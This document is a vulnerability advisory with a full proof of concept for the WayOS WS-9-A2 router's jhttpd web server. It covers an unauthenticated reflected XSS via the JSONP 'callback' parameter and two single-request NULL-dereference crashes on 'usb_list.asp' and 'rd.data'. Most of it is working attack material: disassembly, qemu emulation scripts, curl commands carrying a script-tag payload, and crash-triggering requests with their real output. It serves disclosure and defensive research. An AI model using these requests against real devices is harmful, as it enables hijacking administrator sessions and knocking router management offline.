# WayOS WS-9-A2

- Vendor: Shenzhen WayOS Technology (维盟)
- Product: WS-9-A2 intelligent gateway / multi-WAN router (`jhttpd`, 80/tcp; shared `-vue-aiv3` web stack: WF-800P B1, WSR-340, FBM-220G)
- Firmware Version: 23.04.07V (built 2023-04-08 04:25:06, SVN 83325, image `WS_9_A2-23.04.07V-vue-aiv3.trx`)
- Vulnerability Type: Unauthenticated Reflected XSS (CWE-79) + Unauthenticated NULL-Pointer-Dereference DoS (CWE-476, two independent instances)

## Overview

WayOS WS-9-A2's HTTP management daemon `/usr/sbin/jhttpd` (80/tcp, MIPS32 LE, 428-entry CGI route table) carries three independent vulnerabilities triggerable **with no cookie or session at all**:

1. **Reflected XSS** — five JSONP endpoints `sprintf` the `callback` parameter verbatim into `try{%s(%s);}catch(e){}`, with the response header fixed to `Content-Type: text/html;charset=gb2312`;
2. **NULL-dereference DoS (missing `path`)** — `upload_manage/list.htm` ≡ `usb_list.asp` (same handler `0x49e208`) calls `strstr(path, "..")` with no NULL check;
3. **NULL-dereference DoS (missing `t`)** — `rd.data` (`0x46f7e0`) null-checks `i` and `uid` but not `t`, so a bare request crashes on `strcmp(NULL, …)`.

A single unauthenticated request that demonstrates the XSS:

`GET http://127.0.0.1/auth.asp?callback=<script>alert(1)</script>`

The two DoS lines are `GET /usb_list.asp` (missing `path`) and `GET /rd.data` (bare request) — each exits the `jhttpd` main process on the very first request.

## Vulnerability Details

### Entry 1 — unauthenticated reflected XSS (`callback` unescaped + `text/html` header)

Taking `auth.asp` (`0x471794`) as an example, `callback` is passed **directly as `%s` to `sprintf`**:

```
004718a8  lw $a1,-32596($gp)   ; "callback"
004718ac  lw $t9,-32696($gp)   ; "&"
004718b4  jalr $t9             ; get_parm(req, "callback", "&") -> $s7   <- unescaped
...
00471af8  lw $t9,-29912($gp)   ; SYM=sprintf
00471b3c  lw $a2,-32596($gp)   ; format "try{%s(%s);}catch(e){}"
           jalr $t9            ; sprintf(out, "try{%s(%s);}catch(e){}", callback, json)
```

The JSONP format string lives at file offset `0x2434a0` (VA `0x6434a0`) and is shared by several handlers; the response header is fixed to `text/html;charset=gb2312`. Five endpoints reflect `callback` unauthenticated: `auth.asp` (`0x471794`), `wys_ai/wys_ai_wx_network_set.asp` (`0x44302c`), `wys_ai/login.cgi` (`0x4412b0`), `wys_ai/network.data` (`0x441010`), `wys_ai/wys_ai_wx_network_check.asp` (`0x44717c`).

### Entry 2 — NULL-dereference DoS, `upload_manage/list.htm` ≡ `usb_list.asp` (missing `path`)

```
0x49e2a0  get_parm(req, "path", ...) -> return value
0x49e2bc  jalr strstr          ; strstr(path, "..")  <- no NULL check on path
0x49e2cc  beq $v0,$zero,0x49e364
```

The sibling handler `delete2.htm` (`0x4a2378`) **has an `if(!path)` defense**; `list.htm` lacks it — a coding omission.

### Entry 3 — NULL-dereference DoS, `rd.data` (missing `t`)

```
0046f814  jalr $t9             ; get_parm(req, "t", "&") -> $s1
0046f85c  beq $s2,$zero,0x46f878   ; <- NULL check on "i"
0046f878  beq $s3,$zero,0x46f894   ; <- NULL check on "uid"
0046f8b8  jalr $t9             ; strcmp($s1, "...")   <- no NULL check on $s1 (t)!
```

`i` and `uid` are both null-checked, `t` alone is not — proving the author knew to check but missed `t`.

**Key pitfalls**: (1) the XSS `<script>` tag appears verbatim in the response body and is directly visible via `curl` — no real browser is required; (2) the two DoS endpoints **crash the process on the very first request**, so the harness must be restarted before each test case, otherwise every later request returns "connection refused" (a false negative). The verdict must cross-check `base.data` 200/000 plus `jh.log` `SignalFunc_SEGV 11`, not the endpoint's own response code (`list.htm` is itself the crash point and returns 000 directly).

## Proof of Concept

Everything needed is included below — environment setup, helper functions, and all attack commands. No external files are required.

### Environment setup (self-contained)

Firmware: `WS_9_A2-23.04.07V-vue-aiv3.trx` (Ralink MT7621, MIPS32 LE O32). The ELF has `e_flags = 0x70001007` (labeled MIPS64R2 but actually O32), which a 32-bit malta kernel rejects with a full panic, so use `qemu-user` user-mode emulation, not a full system emulator. All commands below run on the analysis host.

```bash
# 1. Unpack firmware: LZMA-alone stream at .trx offset 0x513000
mkdir -p /home/iotsec-zone/wr
python3 -c "import lzma;d=open('WS_9_A2-23.04.07V-vue-aiv3.trx','rb').read();\
open('/home/iotsec-zone/wr/ws9a2.rootfs','wb').write(lzma.LZMADecompressor(format=lzma.FORMAT_ALONE).decompress(d[0x513000:],80_000_000))"

# 2. Network namespace (host port 80 is usually occupied)
ip netns add wayos
ip netns exec wayos ip link set lo up

# 3. tar shim (jhttpd calls busybox tar; without it some branches fail early)
mkdir -p /home/iotsec-zone/wr/shim
printf '#!/bin/sh\nexec /usr/bin/qemu-mipsel -L /home/iotsec-zone/wr/ws9a2 /home/iotsec-zone/wr/ws9a2/bin/busybox tar "$@"\n' > /home/iotsec-zone/wr/shim/tar
chmod +x /home/iotsec-zone/wr/shim/tar

# 4. Start jhttpd
ip netns exec wayos env PATH=/home/iotsec-zone/wr/shim:/usr/bin:/bin \
  nohup /usr/bin/qemu-mipsel -L /home/iotsec-zone/wr/ws9a2 /home/iotsec-zone/wr/ws9a2/usr/sbin/jhttpd >/home/iotsec-zone/wr/jh.log 2>&1 &

# 5. Poll /base.data to 200 (cold start takes >2s)
for i in $(seq 1 40); do
  c=$(ip netns exec wayos curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/base.data)
  [ "$c" = 200 ] && break; sleep 1
done
echo "base.data=$c"
```

Every `curl` **must** carry the `ip netns exec wayos` prefix, otherwise it hits the host nginx (fake 404). Responses use `charset=gb2312` (decode with `curl -o f && iconv -f gb2312 -t utf-8 f`). `/proc/nvram: No such file or directory` in `jh.log` is normal emulation noise.

### Crash self-healing helpers (required by entries 2 and 3)

Entries 2/3 crash `jhttpd` on the first request and it does not auto-restart in emulation. Every probe must go through these helpers, otherwise all requests after the first crash return "connection refused" — a silent false negative.

```bash
RESTART() {
  pkill -f qemu-mipsel; sleep 1
  ip netns exec wayos env PATH=/home/iotsec-zone/wr/shim:/usr/bin:/bin \
    nohup /usr/bin/qemu-mipsel -L /home/iotsec-zone/wr/ws9a2 /home/iotsec-zone/wr/ws9a2/usr/sbin/jhttpd >/home/iotsec-zone/wr/jh.log 2>&1 &
  for i in $(seq 1 40); do
    c=$(ip netns exec wayos curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/base.data)
    [ "$c" = 200 ] && break; sleep 1
  done
}
ALIVE() { ip netns exec wayos curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/base.data; }  # 200=alive, 000=dead
```

The verdict is `base.data` 200/000 plus `SignalFunc_SEGV 11` in `jh.log`, never the crashing endpoint's own response code.

**Entry 1 — Step 1: baseline reflection (no cookie)**

```bash
ip netns exec wayos curl -si "http://127.0.0.1/auth.asp?callback=MKZ7XQ41" | head -8
```

Expected: `HTTP/1.1 200 OK` + `Content-Type: text/html;charset=gb2312` + `try{MKZ7XQ41({"ret":1,...});}catch(e){}`.

**Entry 1 — Step 2: injection verification (`<script>` enters the body verbatim)**

```bash
ip netns exec wayos curl -s "http://127.0.0.1/auth.asp?callback=<script>MKZ7XQ41</script>"
```

Expected: `try{<script>MKZ7XQ41</script>({"ret":1,...});}catch(e){}`.

**Entry 1 — Step 3: verify the other four endpoints**

```bash
for u in wys_ai/wys_ai_wx_network_set.asp wys_ai/login.cgi wys_ai/network.data wys_ai/wys_ai_wx_network_check.asp; do
  echo "== $u"; ip netns exec wayos curl -si "http://127.0.0.1/$u?callback=MKZ7XQ41" | head -6
done
```

Expected: all four carry `text/html;charset=gb2312` and reflect `callback` verbatim.

**Entry 2 — Step 1: trigger the crash (missing `path`)**

```bash
RESTART; ALIVE                                   # 200
ip netns exec wayos curl -s -o /dev/null "http://127.0.0.1/usb_list.asp"
sleep 1; echo "after=$(ALIVE)"                   # expected 000 (process dead)
tail -5 /home/iotsec-zone/wr/jh.log              # expected SignalFunc_SEGV 11
```

**Entry 2 — Step 2: controls with `path` present (survives)**

```bash
RESTART; ip netns exec wayos curl -s -o /dev/null "http://127.0.0.1/usb_list.asp?path=/"; sleep 1; ALIVE  # 200
RESTART; ip netns exec wayos curl -s -o /dev/null "http://127.0.0.1/upload_manage/list.htm?path=/"; sleep 1; ALIVE  # 200 (alias route, same handler)
```

**Entry 3 — Step 1: bare request triggers the crash**

```bash
RESTART; ALIVE                                   # 200
ip netns exec wayos curl -s -o /dev/null "http://127.0.0.1/rd.data"
sleep 1; echo "after=$(ALIVE)"                   # 000
tail -3 /home/iotsec-zone/wr/jh.log              # expected SignalFunc_SEGV 11
```

**Entry 3 — Step 2: missing `t` (giving `i`/`uid` does not help) and with `t` (survives)**

```bash
RESTART; ip netns exec wayos curl -s -o /dev/null "http://127.0.0.1/rd.data?i=1";   sleep 1; ALIVE  # 000
RESTART; ip netns exec wayos curl -s -o /dev/null "http://127.0.0.1/rd.data?uid=1"; sleep 1; ALIVE  # 000
RESTART; ip netns exec wayos curl -s -o /dev/null "http://127.0.0.1/rd.data?t=x";   sleep 1; ALIVE  # 200
RESTART; ip netns exec wayos curl -s -o /dev/null "http://127.0.0.1/rd.data?t=";    sleep 1; ALIVE  # 200 (empty string also survives)
RESTART; ip netns exec wayos curl -s -o /dev/null "http://127.0.0.1/rd.data?t=x&i=1&uid=1"; sleep 1; ALIVE  # 200
```

## Impact

Entry 1: unauthenticated reflected XSS executes arbitrary JavaScript in the victim's browser context — theft of the admin session cookie/token, CSRF chains, phishing; `auth.asp` is the login entry point, so trust is high. Entries 2/3: a single unauthenticated request crashes the `jhttpd` main process (it does not auto-restart in emulation), so periodic repetition can keep the management plane and all HTTP APIs continuously unavailable (DoS).

## Reproduction Result

Entry 1 (real output):

```
$ curl -si "http://127.0.0.1/auth.asp?callback=MKZ7XQ41"
HTTP/1.1 200 OK
Content-Type: text/html;charset=gb2312
try{MKZ7XQ41({"ret":1,"msg":"not user or password err"});}catch(e){}

$ curl -s "http://127.0.0.1/auth.asp?callback=<script>MKZ7XQ41</script>"
try{<script>MKZ7XQ41</script>({"ret":1,"msg":"..."});}catch(e){}
```

Entry 2 (real output; `after` = status of `GET /base.data` after the crash):

```
GET /usb_list.asp                    after=000   DEAD   <- missing path
GET /usb_list.asp?path=/             after=200   alive
GET /upload_manage/list.htm?path=/   after=200   alive
```

On crash, `jh.log` prints `SignalFunc_SEGV 11` and `base.data` changes from 200 to 000.

Entry 3 (real output):

```
GET /rd.data                         after=000   DEAD   <- bare request crashes it
GET /rd.data?i=1                     after=000   DEAD   <- missing t
GET /rd.data?uid=1                   after=000   DEAD   <- missing t
GET /rd.data?t=x                     after=200   alive
GET /rd.data?t=                      after=200   alive
GET /rd.data?t=x&i=1&uid=1           after=200   alive
```

No cookie, auth header, or token was sent at any point. `ai_sn_cgi.data` does not reflect `callback` and is explicitly excluded (negative control). Entry 1 was verified only at the message level (no real browser was set up and no real user was targeted); all testing was against local emulation only.
